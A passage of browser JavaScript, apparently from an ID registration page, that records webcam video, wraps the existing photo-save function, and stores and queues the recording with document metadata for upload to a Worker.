          numberInput && numberInput.value !== null && numberInput.value !== undefined
            ? String(numberInput.value).trim()
            : '';
        if (candidateNumber !== documentNumber) continue;
        var select = typeSelects[index];
        if (select && select.value !== null && select.value !== undefined) {
          return String(select.value).trim();
        }
      }
    } catch (error) {
      return '';
    }
    return '';
  }

  function readDocumentType(documentNumber) {
    var candidates = [window.opener, window.parent];
    for (var index = 0; index < candidates.length; index += 1) {
      var value = documentTypeFrom(candidates[index], documentNumber);
      if (value) return value;
    }
    return 'documento';
  }

  function pad(number) {
    return String(number).padStart(2, '0');
  }

  function localTimestamp(date) {
    return (
      String(date.getFullYear()) +
      pad(date.getMonth() + 1) +
      pad(date.getDate()) +
      '_' +
      pad(date.getHours()) +
      pad(date.getMinutes()) +
      pad(date.getSeconds())
    );
  }

  function createUploadId() {
    try {
      if (window.crypto && typeof window.crypto.randomUUID === 'function') {
        return window.crypto.randomUUID();
      }
    } catch (error) {
      // Fall through to a non-secret uniqueness source.
    }

    var randomValues = [];
    try {
      if (window.crypto && typeof window.crypto.getRandomValues === 'function') {
        var values = new Uint32Array(4);
        window.crypto.getRandomValues(values);
        randomValues = Array.prototype.slice.call(values);
      }
    } catch (error) {
      randomValues = [];
    }
    if (!randomValues.length) {
      randomValues = [Math.random(), Math.random(), Math.random(), Math.random()];
    }
    return (
      String(new Date().getTime()) +
      '-' +
      randomValues
        .map(function (value) {
          return String(value).replace(/[^a-zA-Z0-9]/g, '');
        })
        .join('-')
    );
  }

  function createRecord(blob) {
    var now = new Date();
    var rawDocumentNumber = readDocumentNumber();
    // The Worker rejects empty document metadata (400 invalid_metadata), so a
    // missing/empty #send_id maps to the documented nonempty fallback. The
    // existing filename fallbacks and the local photo save are unchanged.
    var documentNumber = rawDocumentNumber || 'sin-documento';
    var documentType = readDocumentType(rawDocumentNumber);
    var filename =
      sanitizeFileComponent(documentType, 'documento') +
      '-' +
      sanitizeFileComponent(rawDocumentNumber, 'sin-documento') +
      '-' +
      localTimestamp(now) +
      '.webm';

    return {
      upload_id: createUploadId(),
      blob: blob,
      filename: filename,
      document_type: documentType,
      document_number: documentNumber,
      recorded_at: now.toISOString(),
      created_at: now.toISOString(),
      attempts: 0,
      building_id: config.buildingId,
      mime_type: blob.type || selectedMimeType,
    };
  }

  function invokeOriginalSave(receiver, args, session) {
    // Wrap jQuery.ajax only for the synchronous duration of the original V1
    // save, then hold the save latch until that request's always callback so a
    // second click cannot be accepted while the local AJAX is still pending.
    var originalAjax = window.jQuery && window.jQuery.ajax;
    var ajaxSeen = false;
    var finished = false;

    function finishLocalSave() {
      if (finished) return;
      finished = true;
      if (originalAjax) window.jQuery.ajax = originalAjax;
      resetRecordingAfterSave(session);
      saveInProgress = false;
    }

    if (originalAjax) {
      window.jQuery.ajax = function (options) {
        var xhr = originalAjax.apply(this, arguments);
        if (options && options.url === 'test.php' && xhr && typeof xhr.always === 'function') {
          ajaxSeen = true;
          xhr.always(finishLocalSave);
        }
        return xhr;
      };
    }

    try {
      var result = originalSavePhoto.apply(receiver, args);
      if (!ajaxSeen) finishLocalSave();
      return result;
    } catch (error) {
      finishLocalSave();
      throw error;
    }
  }

  function wrappedSavePhoto() {
    if (saveInProgress) return undefined;
    var session = recordingSession;
    if (!session || !originalSavePhoto) {
      return originalSavePhoto ? originalSavePhoto.apply(this, arguments) : undefined;
    }

    saveInProgress = true;
    var receiver = this;
    var args = arguments;
    var finalization;
    try {
      finalization = finalizeRecording(session);
    } catch (error) {
      finalization = Promise.resolve(null);
    }

    return settleWithin(finalization, config.finalizationTimeoutMs).then(function (blob) {
      if (!blob) return invokeOriginalSave(receiver, args, session);

      var record;
      try {
        record = createRecord(blob);
      } catch (error) {
        return invokeOriginalSave(receiver, args, session);
      }

      var storageOperation = Promise.resolve().then(function () {
        return putRecord(record);
      });
      return settleWithin(storageOperation, config.storageTimeoutMs).then(function () {
        // Begin one queued upload after storage settles or times out. The
        // original save is deliberately not held for network completion, and
        // the direct upload runs even if the outbox put failed.
        enqueueRecordUpload(record, false);
        return invokeOriginalSave(receiver, args, session);
      });
    });
  }

  if (originalSavePhoto && selectedMimeType) {
    window.save_photo = wrappedSavePhoto;
  }

  if (selectedMimeType && window.Webcam) {
    if (typeof window.Webcam.on === 'function') {
      window.Webcam.on('live', startRecording);
    }
    if (window.Webcam.live && window.Webcam.stream) startRecording();
  }

  if (typeof window.addEventListener === 'function') {
    window.addEventListener('online', resumePendingUploads);
  }
  resumePendingUploads();
})();
